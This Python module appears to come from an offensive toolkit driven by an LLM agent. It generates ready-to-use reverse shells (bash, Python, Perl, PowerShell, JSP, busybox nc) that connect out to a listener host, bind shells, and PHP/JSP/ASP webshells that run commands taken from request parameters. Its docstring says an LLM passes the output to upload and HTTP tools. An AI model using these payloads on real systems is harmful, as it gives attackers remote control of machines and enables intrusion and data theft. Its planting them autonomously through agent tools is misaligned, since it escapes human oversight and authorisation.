"""Per-shell payload generation for reverse / bind / web shells.

Templates are intentionally minimal one-liners (or shortest functional snippet)
because the LLM passes the result to upload_file or http() and we want the
payload size predictable. Defensive: lhost is validated (IPv4 / hostname) and
lport must be in 1-65535.
"""
import ipaddress
import re

_HOSTNAME_RE = re.compile(r"^[A-Za-z0-9._-]+$")
_KNOWN_SHELLS = {"bash", "python", "php", "perl", "jsp", "ps1", "busybox"}
_KNOWN_KINDS = {"reverse_shell", "bind_shell", "webshell"}


def _validate_lhost(lhost: str) -> str:
    try:
        ipaddress.ip_address(lhost)
        return lhost
    except ValueError:
        pass
    if _HOSTNAME_RE.match(lhost):
        return lhost
    raise ValueError(f"invalid lhost '{lhost}' — must be IP or [A-Za-z0-9._-]+")


def _validate_lport(lport: int, *, kind: str) -> int:
    """Validate lport. For webshell, port is unused so we allow 0. For
    reverse_shell / bind_shell, port must be 1-65535."""
    if kind == "webshell":
        if not (0 <= lport <= 65535):
            raise ValueError(f"port out of range: {lport} — must be in 0-65535 (webshell)")
        return lport
    if not (1 <= lport <= 65535):
        raise ValueError(f"port out of range: {lport} — must be in 1-65535")
    return lport


def generate_payload(*, kind: str, shell: str, lhost: str, lport: int) -> str:
    """Return a payload string for the given (kind, shell, lhost, lport).

    Args:
        kind: 'reverse_shell' | 'bind_shell' | 'webshell'.
        shell: 'bash' | 'python' | 'php' | 'perl' | 'jsp' | 'ps1' | 'busybox'.
        lhost: IPv4/IPv6/hostname for the listener (reverse) or bind interface.
        lport: 1-65535 (or 0 for webshell which doesn't use a port).

    Raises:
        ValueError: unknown kind/shell, invalid lhost format, or port out of range.
    """
    if kind not in _KNOWN_KINDS:
        raise ValueError(f"unsupported kind '{kind}'")
    if shell not in _KNOWN_SHELLS:
        raise ValueError(f"unsupported shell '{shell}'")
    _validate_lhost(lhost)
    _validate_lport(lport, kind=kind)

    if kind == "reverse_shell":
        return _reverse_shell(shell, lhost, lport)
    if kind == "bind_shell":
        return _bind_shell(shell, lhost, lport)
    return _webshell(shell)


def _reverse_shell(shell: str, lhost: str, lport: int) -> str:
    if shell == "bash":
        return f"bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'"
    if shell == "python":
        return (
            f"python3 -c \"import socket,subprocess,os;"
            f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
            f"s.connect(('{lhost}',{lport}));"
            f"os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
            f"subprocess.call(['/bin/sh','-i'])\""
        )
    if shell == "php":
        return (
            f"<?php $sock=fsockopen('{lhost}',{lport});exec('/bin/sh -i <&3 >&3 2>&3'); ?>"
        )
    if shell == "perl":
        return (
            f"perl -e 'use Socket;$i=\"{lhost}\";$p={lport};"
            f"socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
            f"if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");"
            f"open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'"
        )
    if shell == "ps1":
        return (
            f"powershell -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});"
            f"$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0)"
            f"{{$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);"
            f"$r=(iex $d 2>&1 | Out-String);$rb=([text.encoding]::ASCII).GetBytes($r);"
            f"$s.Write($rb,0,$rb.Length);$s.Flush()}}\""
        )
    if shell == "jsp":
        return (
            f"<% Runtime.getRuntime().exec(new String[]"
            f"{{'/bin/bash','-c','bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'}}); %>"
        )
    if shell == "busybox":
        return f"busybox nc {lhost} {lport} -e /bin/sh"
    raise ValueError(f"reverse_shell not implemented for '{shell}'")


def _bind_shell(shell: str, lhost: str, lport: int) -> str:
    if shell == "bash":
        return f"nc -lvnp {lport} -e /bin/bash"
    if shell == "ps1":
        return (
            f"powershell -nop -c \"$l=[System.Net.Sockets.TcpListener]{lport};"
            f"$l.Start();$c=$l.AcceptTcpClient();$s=$c.GetStream();"
            f"[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length))-ne 0)"
            f"{{$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);"
            f"$r=(iex $d 2>&1|Out-String);$rb=([text.encoding]::ASCII).GetBytes($r);"
            f"$s.Write($rb,0,$rb.Length)}}\""
        )
    raise ValueError(f"bind_shell not implemented for '{shell}'")


def _webshell(shell: str) -> str:
    if shell == "php":
        return "<?php system($_GET['c']); ?>"
    if shell == "jsp":
        return (
            "<% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>"
        )
    if shell == "ps1":
        return (
            "<%@ Page Language=\"VB\" %><%Eval(Request(\"c\"))%>"
        )
    raise ValueError(f"webshell not implemented for '{shell}'")
